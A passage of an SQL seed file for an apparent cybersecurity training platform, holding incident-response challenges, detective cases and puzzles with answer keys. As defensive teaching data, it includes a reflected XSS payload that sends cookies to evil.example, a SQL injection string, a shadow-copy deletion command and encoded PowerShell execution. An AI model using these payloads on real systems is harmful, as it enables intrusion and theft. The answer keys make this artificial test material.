      "title": "Contain Persistence Mechanism",
      "prompt": "Besides resetting the password and revoking sessions, what persistence artifact created at 02:13:20 MUST be removed?",
      "inputType": "multiple_choice",
      "options": ["Chrome browser cache", "The malicious OAuth app consent (MailSync-Backup-v2)", "The Chicago VPN gateway", "The user''s MacBook hostname"],
      "hint": "Look at the final log line at 02:13:20.",
      "expectedAnswer": "The malicious OAuth app consent (MailSync-Backup-v2)",
      "explanation": "OAuth app tokens grant persistent mailbox access even after a password reset unless explicitly revoked."
    }
  ]'::jsonb,
  'Account Compromise via Leaked Password + MFA Push Fatigue, followed by Malicious OAuth App Persistence.',
  'Attackers possessed Maya''s password, triggered 10 rapid MFA prompts from a Tor exit node until push #10 was approved, and immediately registered a rogue OAuth application (`MailSync-Backup-v2`) to retain mailbox access. Number-matching MFA or FIDO2 keys prevent push fatigue.',
  150,
  true
),
(
  'Beacon in the Dark',
  'network-intrusion-beacon-dark',
  'Network Intrusion',
  'Intermediate',
  'Analyze simulated firewall NetFlow and DNS logs to detect command-and-control (C2) beaconing.',
  'The SOC noticed unusual outbound bandwidth from workstation WS-ENG-09 (10.14.2.88) during off-hours. Examine the simulated network flow table and DNS query logs to pinpoint the C2 infrastructure and exfiltration channel.',
  '{
    "artifactType": "network",
    "netflow": [
      {"time": "23:01:00", "src": "10.14.2.88:51422", "dst": "203.0.113.99:8443", "proto": "TCP", "bytesOut": 420, "bytesIn": 180, "duration": "0.3s"},
      {"time": "23:02:00", "src": "10.14.2.88:51429", "dst": "203.0.113.99:8443", "proto": "TCP", "bytesOut": 424, "bytesIn": 180, "duration": "0.3s"},
      {"time": "23:03:00", "src": "10.14.2.88:51434", "dst": "203.0.113.99:8443", "proto": "TCP", "bytesOut": 418, "bytesIn": 180, "duration": "0.3s"},
      {"time": "23:04:00", "src": "10.14.2.88:51441", "dst": "203.0.113.99:8443", "proto": "TCP", "bytesOut": 422, "bytesIn": 180, "duration": "0.3s"},
      {"time": "23:05:12", "src": "10.14.2.88:53210", "dst": "10.14.0.10:53", "proto": "UDP", "bytesOut": 1890, "bytesIn": 240, "duration": "0.1s"}
    ],
    "dnsQueries": [
      "23:00:58 A cdn-telemetry-update.example -> 203.0.113.99",
      "23:05:12 TXT 7365637265745f64625f6b6579.exfil.cdn-telemetry-update.example -> NXDOMAIN",
      "23:05:14 TXT 70617373776f72645f64756d70.exfil.cdn-telemetry-update.example -> NXDOMAIN"
    ]
  }'::jsonb,
  '[
    {
      "stepNumber": 1,
      "title": "Spot the C2 Beaconing Indicator",
      "prompt": "Which pattern in the NetFlow logs confirms automated Command-and-Control (C2) beaconing?",
      "inputType": "multiple_choice",
      "options": ["Random streaming video traffic on port 443", "Fixed 60-second periodic connections to 203.0.113.99:8443 with uniform ~420-byte payloads", "Normal DHCP renewal traffic", "Internal print spooler traffic"],
      "hint": "Look at the timestamps and byte counts to 203.0.113.99:8443.",
      "expectedAnswer": "Fixed 60-second periodic connections to 203.0.113.99:8443 with uniform ~420-byte payloads",
      "explanation": "Automated implants check in on regular intervals (every 60s) sending nearly identical heartbeat sizes."
    },
    {
      "stepNumber": 2,
      "title": "Decode the DNS Subdomain Activity",
      "prompt": "What technique is demonstrated by the TXT queries like `7365637265745f64625f6b6579.exfil.cdn-telemetry-update.example`?",
      "inputType": "multiple_choice",
      "options": ["DNS over HTTPS optimization", "DNS Tunneling / Hex-encoded data exfiltration", "Reverse PTR lookup", "SPF validation"],
      "hint": "Notice the hex string (`73656372...` = `secret_db_key`) prepended as a subdomain.",
      "expectedAnswer": "DNS Tunneling / Hex-encoded data exfiltration",
      "explanation": "Encoding stolen strings into hex subdomains of an attacker-controlled authoritative DNS zone bypasses HTTP/TCP egress filters."
    },
    {
      "stepNumber": 3,
      "title": "Prioritize Network Containment",
      "prompt": "What is the most effective immediate network containment step?",
      "inputType": "multiple_choice",
      "options": ["Reboot the DNS server only", "Isolate host 10.14.2.88 via EDR/NAC and sinkhole/block 203.0.113.99 and cdn-telemetry-update.example", "Disable all internal Wi-Fi", "Open port 8443 inbound"],
      "hint": "You must stop both the compromised host and the external IOCs.",
      "expectedAnswer": "Isolate host 10.14.2.88 via EDR/NAC and sinkhole/block 203.0.113.99 and cdn-telemetry-update.example",
      "explanation": "Host isolation stops ongoing exfiltration while DNS sinkholing and IP blocking prevent any other infected hosts from communicating."
    }
  ]'::jsonb,
  'Host WS-ENG-09 (10.14.2.88) is infected with a C2 implant beaconing to 203.0.113.99:8443 and exfiltrating hex-encoded secrets via DNS tunneling.',
  'Consistent 60-second outbound intervals with ~420B packets reveal C2 heartbeats. Furthermore, the hex subdomains (`7365637265745f64625f6b6579` = `secret_db_key` and `70617373776f72645f64756d70` = `password_dump`) confirm covert DNS exfiltration.',
  175,
  true
),
(
  'S3 Bucket Exposure & API Exfil',
  'data-breach-s3-api-exfil',
  'Data Breach Investigation',
  'Intermediate',
  'Examine cloud audit logs and web server access logs to determine how customer invoices were leaked.',
  'An external security researcher notified FinLedger Corp that customer PDF invoices appeared on a public index. Review the simulated CloudTrail/storage audit events and API gateway logs to reconstruct the root cause.',
  '{
    "artifactType": "logs",
    "cloudAudit": [
      "14:10:02 IAM_USER=ci-deploy-bot Action=PutBucketPolicy Bucket=finledger-invoices-prod Policy={\"Effect\":\"Allow\",\"Principal\":\"*\",\"Action\":\"s3:GetObject\"}",
      "14:12:44 ANONYMOUS_GET s3://finledger-invoices-prod/inv_2026_001.pdf -> 200 OK"
    ],
    "apiLogs": [
      "15:01:02 GET /api/v1/invoices/1001 Authorization: Bearer eyJ...user44 -> 200 OK (14 KB)",
      "15:01:03 GET /api/v1/invoices/1002 Authorization: Bearer eyJ...user44 -> 200 OK (16 KB)",
      "15:01:04 GET /api/v1/invoices/1003 Authorization: Bearer eyJ...user44 -> 200 OK (12 KB)",
      "15:01:05 GET /api/v1/invoices/1004 Authorization: Bearer eyJ...user44 -> 200 OK (15 KB)"
    ]
  }'::jsonb,
  '[
    {
      "stepNumber": 1,
      "title": "Pinpoint the Cloud Misconfiguration",
      "prompt": "What exact change made `finledger-invoices-prod` publicly readable at 14:10:02?",
      "inputType": "multiple_choice",
      "options": ["Enabling server-side encryption", "ci-deploy-bot applied a bucket policy allowing Principal ''*'' to call s3:GetObject", "Rotating TLS keys", "Enabling S3 access logging"],
      "hint": "Inspect the PutBucketPolicy JSON statement.",
      "expectedAnswer": "ci-deploy-bot applied a bucket policy allowing Principal ''*'' to call s3:GetObject",
      "explanation": "Principal ''*'' with s3:GetObject grants unauthenticated public read access to every object in the bucket."
    },
    {
      "stepNumber": 2,
      "title": "Identify the Secondary API Flaw",
      "prompt": "Look at the 15:01 API logs for user44. Why is sequential enumeration returning 200 OK a severe issue?",
      "inputType": "multiple_choice",
      "options": ["Slow database indexing", "Broken Object Level Authorization (BOLA / IDOR) lets one authenticated user read any invoice ID", "CORS header missing", "HTTP/1.1 keep-alive enabled"],
      "hint": "One user token is requesting sequential invoice IDs 1001, 1002, 1003, 1004.",
      "expectedAnswer": "Broken Object Level Authorization (BOLA / IDOR) lets one authenticated user read any invoice ID",
      "explanation": "The API fails to check whether user44 owns invoices 1001â€“1004 before returning them."
    },
    {
      "stepNumber": 3,
      "title": "Recommend Remediation",
      "prompt": "Which remediation pair addresses BOTH exposure paths?",
      "inputType": "multiple_choice",
      "options": ["Enable Block Public Access on S3 + enforce server-side ownership checks and UUIDs on /api/v1/invoices", "Rename the bucket only", "Rate-limit login page only", "Switch from JSON to XML"],
      "hint": "You must lock down the storage policy and fix authorization in the API code.",
      "expectedAnswer": "Enable Block Public Access on S3 + enforce server-side ownership checks and UUIDs on /api/v1/invoices",
      "explanation": "Blocking public bucket ACLs/policies and enforcing BOLA authorization checks eliminates both leak vectors."
    }
  ]'::jsonb,
  'Dual Root Cause: Public S3 Bucket Policy (`Principal: "*"`) combined with Broken Object Level Authorization (IDOR) on `/api/v1/invoices/{id}`.',
  'Breaches often involve compounded misconfigurations. Here, a CI bot inadvertently exposed the S3 bucket publicly, and the API endpoint also lacked per-object tenant authorization checks, enabling automated scraping.',
  175,
  true
),
(
  'ShopPulse Checkout Flaw',
  'website-vulnerability-shoppulse',
  'Website Vulnerability',
  'Intermediate',
  'Audit simulated HTTP requests and responses on a demo storefront to uncover SQLi, XSS, and cookie flaws.',
  'Before ShopPulse launches its student merchandise store, you are asked to review three HTTP captures from the QA staging environment and classify every security weakness.',
  '{
    "artifactType": "http",
    "captures": [
      {
        "name": "Capture A: Product Search",
        "request": "GET /products/search?q='' OR 1=1-- HTTP/1.1",
        "response": "HTTP/1.1 500 Internal Server Error\n{\"error\": \"psycopg2.errors.SyntaxError: syntax error at or near ''OR'' in SELECT * FROM products WHERE name LIKE ''%'' OR 1=1--%''\"}"
      },
      {
        "name": "Capture B: Promo Banner",
        "request": "GET /promo?msg=<script>fetch(''https://evil.example/?c=''+document.cookie)</script>",
        "response": "HTTP/1.1 200 OK\n<div class=\"banner\">Promo: <script>fetch(''https://evil.example/?c=''+document.cookie)</script></div>"
      },
      {
        "name": "Capture C: Login Response",
        "request": "POST /auth/login",
        "response": "HTTP/1.1 200 OK\nSet-Cookie: session_id=9f81bc22a9; Path=/; SameSite=Lax"
      }
    ]
  }'::jsonb,
  '[
    {
      "stepNumber": 1,
      "title": "Classify Capture A",
      "prompt": "What two flaws are exposed in Capture A?",
      "inputType": "multiple_choice",
      "options": ["Reflected XSS and CSRF", "SQL Injection (string concatenation) + Verbose database error leakage", "Open Redirect + Weak TLS", "SSRF + Path Traversal"],
      "hint": "Notice raw SQL in the 500 error message triggered by `'' OR 1=1--`.",
      "expectedAnswer": "SQL Injection (string concatenation) + Verbose database error leakage",
      "explanation": "The query concatenates user input directly into SQL and leaks raw PostgreSQL syntax errors to the client."
    },
    {
      "stepNumber": 2,
      "title": "Classify Capture B",
      "prompt": "Which vulnerability is shown in Capture B?",
      "inputType": "multiple_choice",
      "options": ["Reflected Cross-Site Scripting (XSS)", "Clickjacking", "XML External Entity (XXE)", "Directory Listing"],
      "hint": "The `msg` query parameter is echoed unescaped into the HTML DOM.",
      "expectedAnswer": "Reflected Cross-Site Scripting (XSS)",
      "explanation": "Unescaped reflection of `<script>` in the HTML response lets attackers execute arbitrary JS in a victim''s browser."
    },
    {
      "stepNumber": 3,
      "title": "Harden Capture C Cookie",
      "prompt": "Which flags are missing from `Set-Cookie: session_id=9f81bc22a9; Path=/; SameSite=Lax` in production HTTPS?",
      "inputType": "multiple_choice",
      "options": ["Domain=* only", "HttpOnly and Secure", "Expires=1970", "Max-Age=99999999"],
      "hint": "Remember Capture B tried to read `document.cookie`.",
      "expectedAnswer": "HttpOnly and Secure",
      "explanation": "`HttpOnly` blocks JS access to session_id and `Secure` ensures the cookie is only transmitted over encrypted HTTPS."
    }
  ]'::jsonb,
  'Three High-Risk Flaws Found: SQL Injection with Stack Trace Disclosure, Reflected XSS, and Missing HttpOnly/Secure Cookie Flags.',
  'Fixing these requires parameterized SQL queries, generic error handling, contextual HTML output encoding + CSP, and setting `HttpOnly; Secure; SameSite=Lax` on session cookies.',
  175,
  true
),
(
  'LockVault Containment Response',
  'ransomware-incident-lockvault',
  'Ransomware Incident',
  'Advanced',
  'Triage a simulated enterprise ransomware outbreak and choose the proper NIST containment and recovery sequence.',
  'At 06:42 local time, multiple endpoints in the Accounting VLAN begin renaming files with `.lckv` and dropping `README_RESTORE.txt`. Examine the simulated EDR telemetry and choose the exact incident response decisions.',
  '{
    "artifactType": "incident",
    "timeline": [
      "06:15:04 - WS-ACCT-03 opened invoice_macro_2026.xlsm from external email -> spawned powershell.exe -EncodedCommand ...",
      "06:24:19 - Mimikatz-like LSASS memory read detected on WS-ACCT-03 (Domain Admin cached session harvested).",
      "06:31:50 - SMB lateral movement via PsExec from WS-ACCT-03 to FILE-SRV-01 and 14 Accounting hosts.",
      "06:39:11 - Volume Shadow Copies deleted (`vssadmin delete shadows /all /quiet`) on FILE-SRV-01.",
      "06:42:00 - Rapid file encryption begins on FILE-SRV-01 shared drive."
    ],
    "environmentNotes": {
      "offsiteImmutableBackup": "Last verified clean immutable snapshot taken at 02:00 AM.",
      "activeDirectory": "Domain Controller DC-01 shows no encryption yet, but Domain Admin credentials are suspected compromised."
    }
  }'::jsonb,
  '[
    {
      "stepNumber": 1,
      "title": "Identify Initial Access & Lateral Vector",
      "prompt": "Based on the EDR timeline, how did the attacker escalate from WS-ACCT-03 to FILE-SRV-01?",
      "inputType": "multiple_choice",
      "options": ["Zero-day Wi-Fi exploit", "Malicious Excel macro -> LSASS credential dumping -> SMB/PsExec lateral movement", "SQL injection on the printer", "Physical USB drop on DC-01"],
      "hint": "Trace events from 06:15 through 06:31.",
      "expectedAnswer": "Malicious Excel macro -> LSASS credential dumping -> SMB/PsExec lateral movement",
      "explanation": "The macro launched encoded PowerShell, harvested cached Domain Admin creds from LSASS, and spread via PsExec over SMB."
    },
    {
      "stepNumber": 2,
      "title": "Immediate Containment Action",
      "prompt": "What is the FIRST safe containment action to stop encryption spread while preserving forensic evidence?",
      "inputType": "multiple_choice",
      "options": ["Immediately format WS-ACCT-03 and FILE-SRV-01", "Network-isolate infected hosts/VLAN via EDR/switch, disable compromised AD accounts, and preserve RAM/logs", "Pay the ransom immediately", "Email all staff asking them to reboot"],
      "hint": "Never destroy volatile evidence prematurely, and stop SMB spread immediately.",
      "expectedAnswer": "Network-isolate infected hosts/VLAN via EDR/switch, disable compromised AD accounts, and preserve RAM/logs",
      "explanation": "Network containment halts encryption across shares while keeping memory and forensic artifacts intact for root-cause analysis."
    },
    {
      "stepNumber": 3,
      "title": "Safe Eradication & Recovery",
      "prompt": "Before restoring FILE-SRV-01 from the 02:00 AM immutable backup, what critical identity step is required?",
      "inputType": "multiple_choice",
      "options": ["Reset KRBTGT twice (with replication) and rotate all Domain Admin / service passwords after patching the entry vector", "Restore directly to the infected network without credential rotation", "Turn off endpoint protection to speed up copy", "Re-enable SMBv1"],
      "hint": "Remember LSASS was dumped with a Domain Admin session.",
      "expectedAnswer": "Reset KRBTGT twice (with replication) and rotate all Domain Admin / service passwords after patching the entry vector",
      "explanation": "Because Domain Admin credentials were exposed, rotating AD secrets and resetting KRBTGT twice invalidates Golden Tickets before clean restoration."
    }
  ]'::jsonb,
  'Ransomware Outbreak Contained: Macro Execution -> LSASS Dump -> PsExec SMB Spread; Contained via Network Isolation, AD Secret Rotation, and Clean Immutable Restore.',
  'Paying ransom never guarantees recovery and funds threat actors. Rapid network segmentation, preserving forensic RAM/EDR logs, resetting compromised AD/KRBTGT credentials, and restoring from verified immutable backups is the gold-standard response.',
  220,
  true
)
ON CONFLICT (slug) DO NOTHING;

-- ============================================================================
-- 4. MYSTERY & INVESTIGATION CHALLENGES (Detective Cases)
-- ============================================================================
WITH inv1 AS (
  INSERT INTO public.investigations (
    case_number, title, slug, category, difficulty, briefing, suspects, timeline_events, hints, solution, xp_reward, is_published
  )
  VALUES (
    'CASE-CQ-101',
    'The Midnight Exfiltrator',
    'the-midnight-exfiltrator',
    'Insider & Credential Forensics',
    'Beginner',
    'At 01:45 AM, 4.2 GB of unreleased R&D schematics were downloaded from the internal Git/Artifact server `artifactory.internal`. Three employees had access to the repository. Cross-examine badge swipes, VPN sessions, email headers, and firewall egress logs to identify who accessed the compromised account, which account was used, and the attacker''s IP.',
    '[
      {"id": "suspect-elena", "name": "Elena Vance", "role": "Staff Robotics Engineer", "department": "R&D", "alibi": "Claims she was asleep at home in Austin; left the office at 17:30."},
      {"id": "suspect-marcus", "name": "Marcus Chen", "role": "DevOps Administrator", "department": "Infrastructure", "alibi": "Reported working late on maintenance in Server Room B until 23:45."},
      {"id": "suspect-derek", "name": "Derek Hale", "role": "External Contractor", "department": "QA Automation", "alibi": "Contract ended 2 days ago; claims he returned his laptop."}
    ]'::jsonb,
    '[
      {"id": "tl-1", "label": "17:32 - Elena badges out of HQ Main Lobby"},
      {"id": "tl-2", "label": "23:40 - Marcus badges out of Server Room B"},
      {"id": "tl-3", "label": "01:12 - Phishing link clicked from Elena''s personal tablet"},
      {"id": "tl-4", "label": "01:38 - VPN login as elena.vance from 198.51.100.204"},
      {"id": "tl-5", "label": "01:45 - 4.2 GB schematics archive pulled to 198.51.100.204"}
    ]'::jsonb,
    '[
      "Check whether Elena''s physical badge swipe matches the 01:38 AM VPN IP geolocation.",
      "Look at Evidence #3 (Mail Quarantine Alert) to see whose credentials were phished and whether Derek''s contractor IP matches the rogue VPN IP.",
      "Compare the MAC/IP in Derek''s offboarding log with the 01:38 VPN connection."
    ]'::jsonb,
    '{
      "culpritId": "suspect-derek",
      "compromisedAccount": "elena.vance",
      "suspiciousIp": "198.51.100.204",
      "timelineOrder": ["tl-1", "tl-2", "tl-3", "tl-4", "tl-5"],
      "reportSummary": "Former contractor Derek Hale (198.51.100.204) phished Elena Vance''s credentials at 01:12 AM, authenticated via VPN at 01:38 AM using her account, and exfiltrated 4.2 GB of R&D schematics at 01:45 AM."
    }'::jsonb,
    220,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.investigation_evidence (investigation_id, title, evidence_type, source, timestamp_label, content, metadata, clue_summary, is_key_evidence, order_index)
SELECT id, v.title, v.evidence_type, v.source, v.timestamp_label, v.content, v.metadata::jsonb, v.clue_summary, v.is_key_evidence, v.order_index
FROM inv1, (VALUES
  ('Physical Badge Access Log', 'log', 'HQ-AccessControl-DB', '17:32 - 23:40', '17:32:10 | BADGE_OUT | Elena Vance | Door: HQ-Lobby-East\n23:40:05 | BADGE_OUT | Marcus Chen | Door: Server-Room-B\nNo badge activity recorded for Derek Hale (Badge deactivated 2 days prior).', '{"location": "Austin HQ"}', 'Elena and Marcus both physically left HQ before midnight.', false, 1),
  ('VPN Gateway Auth Log', 'network', 'vpn-gw-01.corp', '01:38:11', '2026-12-03T01:38:11Z | AUTH_SUCCESS | user=elena.vance | src_ip=198.51.100.204 | geo=Dallas-VPS | mfa=legacy_otp_reused_session', '{"ip": "198.51.100.204"}', 'Elena''s account logged in from 198.51.100.204 (Dallas VPS), not her home ISP.', true, 2),
  ('Mail Gateway Quarantine Alert', 'email', 'secure-mail-relay', '01:12:04', 'From: it-helpdesk@corp-sso-reset.example\nTo: elena.vance@northstar-corp.example\nNote: User clicked credential reset link from personal tablet at 01:12:04. Originating hosting ASN matches 198.51.100.0/24.', '{"asn": "AS64512"}', 'Elena''s credentials were captured via phishing 26 minutes before the VPN login.', true, 3),
  ('Contractor Offboarding & SSH Bastion History', 'metadata', 'iam-audit-archive', '2 days prior', 'Contractor: Derek Hale (derek.hale)\nKnown personal test VPS IP whitelisted during QA sprint: 198.51.100.204\nStatus: Offboarded, personal VPS IP never removed from legacy firewall allowlist.', '{"matchedIp": "198.51.100.204"}', '198.51.100.204 belongs to former contractor Derek Hale!', true, 4),
  ('Artifactory Transfer & Egress Log', 'file', 'artifactory.internal', '01:45:29', 'GET /artifactory/rd-schematics/v4-bundle.tar.gz | user=elena.vance | client_ip=198.51.100.204 | bytes=4509715660 | status=200', '{"bytes": 4509715660}', '4.2 GB archive downloaded directly to 198.51.100.204 under Elena''s hijacked session.', true, 5)
) AS v(title, evidence_type, source, timestamp_label, content, metadata, clue_summary, is_key_evidence, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.investigation_evidence ie WHERE ie.investigation_id = inv1.id AND ie.order_index = v.order_index);

WITH inv2 AS (
  INSERT INTO public.investigations (
    case_number, title, slug, category, difficulty, briefing, suspects, timeline_events, hints, solution, xp_reward, is_published
  )
  VALUES (
    'CASE-CQ-102',
    'Ghost in the Archive',
    'ghost-in-the-archive',
    'Insider Data Leak & Hidden Artifacts',
    'Intermediate',
    'A confidential product roadmap PDF (`roadmap_q4.pdf`) leaked to a rival tech blog. Internal DLP flagged an outbound Base64-encoded message hidden inside a harmless-looking commit comment and an image metadata tag. Examine the artifacts to uncover the hidden message, the compromised service/employee, and the true insider.',
    '[
      {"id": "suspect-priya", "name": "Priya Nair", "role": "Product Manager", "department": "Product", "alibi": "Author of roadmap_q4.pdf; only accessed it on Google Drive."},
      {"id": "suspect-lucas", "name": "Lucas Grant", "role": "Build Engineer", "department": "Platform", "alibi": "Claims he only pushed routine CSS tweaks on Tuesday."},
      {"id": "suspect-hannah", "name": "Hannah Kim", "role": "Security Intern", "department": "AppSec", "alibi": "Ran automated license scans at 16:00."}
    ]'::jsonb,
    '[
      {"id": "tl-1", "label": "14:05 - Priya shares roadmap_q4.pdf with internal Product group"},
      {"id": "tl-2", "label": "15:18 - Lucas mounts USB drive and copies roadmap_q4.pdf"},
      {"id": "tl-3", "label": "15:24 - Lucas embeds Base64 drop instruction in commit comment"},
      {"id": "tl-4", "label": "15:40 - Outbound POST to paste-mirror.example from Lucas''s workstation"}
    ]'::jsonb,
    '[
      "Decode the Base64 string found in the Git commit metadata: `ZHJvcF9hdF9wYXN0ZV9taXJyb3JfOTk=`.",
      "Compare the USB serial number in the endpoint DLP log with the workstation hostname.",
      "Check the proxy outbound log at 15:40 to confirm who uploaded the archive."
    ]'::jsonb,
    '{
      "culpritId": "suspect-lucas",
      "compromisedAccount": "lucas.grant",
      "suspiciousIp": "10.88.14.61",
      "hiddenMessage": "drop_at_paste_mirror_99",
      "timelineOrder": ["tl-1", "tl-2", "tl-3", "tl-4"],
      "reportSummary": "Build Engineer Lucas Grant (10.88.14.61) copied roadmap_q4.pdf via USB, hid the drop instruction `drop_at_paste_mirror_99` in Base64 inside a CSS commit comment, and exfiltrated the file to paste-mirror.example at 15:40."
    }'::jsonb,
    250,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.investigation_evidence (investigation_id, title, evidence_type, source, timestamp_label, content, metadata, clue_summary, is_key_evidence, order_index)
SELECT id, v.title, v.evidence_type, v.source, v.timestamp_label, v.content, v.metadata::jsonb, v.clue_summary, v.is_key_evidence, v.order_index
FROM inv2, (VALUES
  ('SharePoint / Drive Access Audit', 'log', 'docs-audit.corp', '14:05:19', '14:05:19 | SHARE | owner=priya.nair | file=roadmap_q4.pdf | scope=internal_all_staff\n15:12:00 | VIEW_DOWNLOAD | user=lucas.grant | file=roadmap_q4.pdf | ip=10.88.14.61', '{"ip": "10.88.14.61"}', 'Lucas downloaded roadmap_q4.pdf at 15:12 from 10.88.14.61.', true, 1),
  ('Endpoint DLP & USB Event', 'file', 'edr-dlp-agent', '15:18:42', 'Host: WKSTN-BUILD-11 (IP: 10.88.14.61, Assigned: lucas.grant)\nEvent: USB_MASS_STORAGE_WRITE | File: roadmap_q4.pdf -> E:\\archive\\roadmap_q4.pdf', '{"host": "WKSTN-BUILD-11"}', 'roadmap_q4.pdf was copied to external USB on Lucas''s workstation.', true, 2),
  ('Git Commit Metadata Artifact', 'metadata', 'git.internal/web-ui', '15:24:10', 'Commit: a84f21c | Author: lucas.grant <lucas.grant@northstar-corp.example>\nDiff in styles.css:\n/* theme-sync: ZHJvcF9hdF9wYXN0ZV9taXJyb3JfOTk= */', '{"encoding": "base64"}', 'Suspicious Base64 comment embedded in a CSS commit by lucas.grant.', true, 3),
  ('Corporate Web Proxy Egress Log', 'network', 'proxy-02.corp', '15:40:03', '15:40:03 | src=10.88.14.61 | user=lucas.grant | method=POST | url=https://paste-mirror.example/api/upload | size=3842010 | status=201', '{"dest": "paste-mirror.example"}', 'Large encrypted zip uploaded from Lucas''s IP to paste-mirror.example.', true, 4),
  ('AppSec License Scan Report', 'log', 'ci-scanner', '16:00:00', 'Triggered by: hannah.kim | Repo: core-api | Result: 0 GPL violations | Network egress: internal only.', '{}', 'Red herring: Hannah''s 16:00 scan stayed strictly internal.', false, 5)
) AS v(title, evidence_type, source, timestamp_label, content, metadata, clue_summary, is_key_evidence, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.investigation_evidence ie WHERE ie.investigation_id = inv2.id AND ie.order_index = v.order_index);

WITH inv3 AS (
  INSERT INTO public.investigations (
    case_number, title, slug, category, difficulty, briefing, suspects, timeline_events, hints, solution, xp_reward, is_published
  )
  VALUES (
    'CASE-CQ-103',
    'Shadow Beacon on Subnet 14',
    'shadow-beacon-subnet-14',
    'Network & Endpoint Intrusion',
    'Advanced',
    'An IDS sensor flagged encrypted Cobalt-like beaconing on Subnet 10.14.0.0/24 targeting external IP `45.83.220.14`. Determine which employee workstation was compromised, which suspect account was targeted, and how the initial payload entered the network.',
    '[
      {"id": "suspect-nina", "name": "Nina Patel", "role": "Finance Analyst", "department": "Finance", "alibi": "Opened an attached shipping invoice PDF from a vendor around 09:15."},
      {"id": "suspect-omar", "name": "Omar Farooq", "role": "Network Engineer", "department": "NetOps", "alibi": "Updated switch firmware on 10.14.0.2 at 08:30."},
      {"id": "suspect-chloe", "name": "Chloe Park", "role": "HR Recruiter", "department": "People Ops", "alibi": "Interviewed candidates all morning; workstation locked."}
    ]'::jsonb,
    '[
      {"id": "tl-1", "label": "09:14 - Phishing email with invoice_tracker.lnk.zip arrives for nina.patel"},
      {"id": "tl-2", "label": "09:16 - cmd.exe spawns powershell.exe on WS-FIN-04 (10.14.0.44)"},
      {"id": "tl-3", "label": "09:18 - Scheduled task UpdaterSvc created for persistence"},
      {"id": "tl-4", "label": "09:20 - Outbound HTTPS C2 beacon starts from 10.14.0.44 to 45.83.220.14"}
    ]'::jsonb,
    '[
      "Use the DHCP lease log to map MAC address 00:1A:2B:3C:4D:99 (the beaconing host) to an IP and hostname.",
      "Correlate the hostname with Windows Process Creation Event 4688.",
      "Verify the external C2 IP in the NetFlow summary."
    ]'::jsonb,
    '{
      "culpritId": "suspect-nina",
      "compromisedAccount": "nina.patel",
      "suspiciousIp": "45.83.220.14",
      "timelineOrder": ["tl-1", "tl-2", "tl-3", "tl-4"],
      "reportSummary": "Finance Analyst Nina Patel''s workstation WS-FIN-04 (10.14.0.44) was compromised at 09:16 via a malicious shortcut inside invoice_tracker.lnk.zip, establishing scheduled-task persistence and C2 beaconing to 45.83.220.14."
    }'::jsonb,
    280,
    true
  )
  ON CONFLICT (slug) DO UPDATE SET title = EXCLUDED.title
  RETURNING id
)
INSERT INTO public.investigation_evidence (investigation_id, title, evidence_type, source, timestamp_label, content, metadata, clue_summary, is_key_evidence, order_index)
SELECT id, v.title, v.evidence_type, v.source, v.timestamp_label, v.content, v.metadata::jsonb, v.clue_summary, v.is_key_evidence, v.order_index
FROM inv3, (VALUES
  ('DHCP Lease Table (Subnet 14)', 'network', 'dhcp-01.corp', '08:00 - 10:00', '10.14.0.18 | MAC: 00:1A:2B:3C:4D:11 | Host: WS-NET-02 (omar.farooq)\n10.14.0.44 | MAC: 00:1A:2B:3C:4D:99 | Host: WS-FIN-04 (nina.patel)\n10.14.0.72 | MAC: 00:1A:2B:3C:4D:55 | Host: WS-HR-07 (chloe.park)', '{"compromisedHost": "WS-FIN-04"}', 'Maps 10.14.0.44 to WS-FIN-04 used by nina.patel.', true, 1),
  ('Email Delivery Log', 'email', 'mail-gateway', '09:14:22', 'To: nina.patel@northstar-corp.example | Subject: Urgent Freight Invoice #8841 | Attachment: invoice_tracker.lnk.zip | Verdict: Delivered (bypassed legacy extension filter)', '{}', 'Suspicious .lnk.zip archive delivered to Nina Patel at 09:14.', true, 2),
  ('Windows Event 4688 (Process Creation)', 'log', 'WS-FIN-04', '09:16:08', 'Host: WS-FIN-04 | User: nina.patel\nParent: explorer.exe -> cmd.exe /c powershell -w hidden -nop -enc JABj...\n09:18:12 | schtasks /create /tn "UpdaterSvc" /tr "C:\\Users\\nina.patel\\AppData\\Local\\upd.exe"', '{}', 'Execution of malicious shortcut followed by scheduled-task persistence.', true, 3),
  ('Perimeter Firewall NetFlow Summary', 'network', 'fw-edge-01', '09:20:00', 'src=10.14.0.44 -> dst=45.83.220.14:443 | proto=TCP | interval=30s | threat_intel=KNOWN_C2_NODE', '{"c2Ip": "45.83.220.14"}', '10.14.0.44 is actively beaconing to known C2 IP 45.83.220.14.', true, 4),
  ('Switch Firmware Change Ticket', 'metadata', 'netops-cmdb', '08:30:00', 'CHG-4410: Omar Farooq patched SW-SUB14-01 firmware. Checksum verified against vendor SHA-256.', '{}', 'Red herring: Omar''s maintenance was legitimate and hash-verified.', false, 5)
) AS v(title, evidence_type, source, timestamp_label, content, metadata, clue_summary, is_key_evidence, order_index)
WHERE NOT EXISTS (SELECT 1 FROM public.investigation_evidence ie WHERE ie.investigation_id = inv3.id AND ie.order_index = v.order_index);

-- ============================================================================
-- 5. CYBERSECURITY PUZZLES (All 10 categories + rich cryptography progression)
-- ============================================================================
INSERT INTO public.puzzles (
  title, slug, category, difficulty, prompt, workspace_data, hint, accepted_answers, solution_explanation, base_points, is_published
)
VALUES
(
  'Shift in the Shadows',
  'caesar-shift-shadows',
  'Caesar Cipher',
  'Easy',
  'An intercepted note uses a classic Caesar rotation cipher (ROT-13). Decode the ciphertext to recover the secret flag.',
  '{"artifact": "PLORE{pnrfne_fuvsg_qrpbqrq}", "cipherType": "Caesar / ROT-N", "notes": "Braces {} and underscores _ are unchanged; letters A-Z are shifted uniformly."}'::jsonb,
  'ROT-13 shifts each letter 13 places backward/forward in the alphabet (P -> C, L -> Y...).',
  '["CYBER{caesar_shift_decoded}", "caesar_shift_decoded"]'::jsonb,
  'Applying a shift of 13 to `PLORE{pnrfne_fuvsg_qrpbqrq}` yields `CYBER{caesar_shift_decoded}`.',
  80,
  true
),
(
  'Encoded Payload Drop',
  'base64-encoded-payload-drop',
  'Base64 Decoding',
  'Easy',
  'A suspicious PowerShell command contains a Base64-encoded string. Decode it cleanly to reveal the target staging domain.',
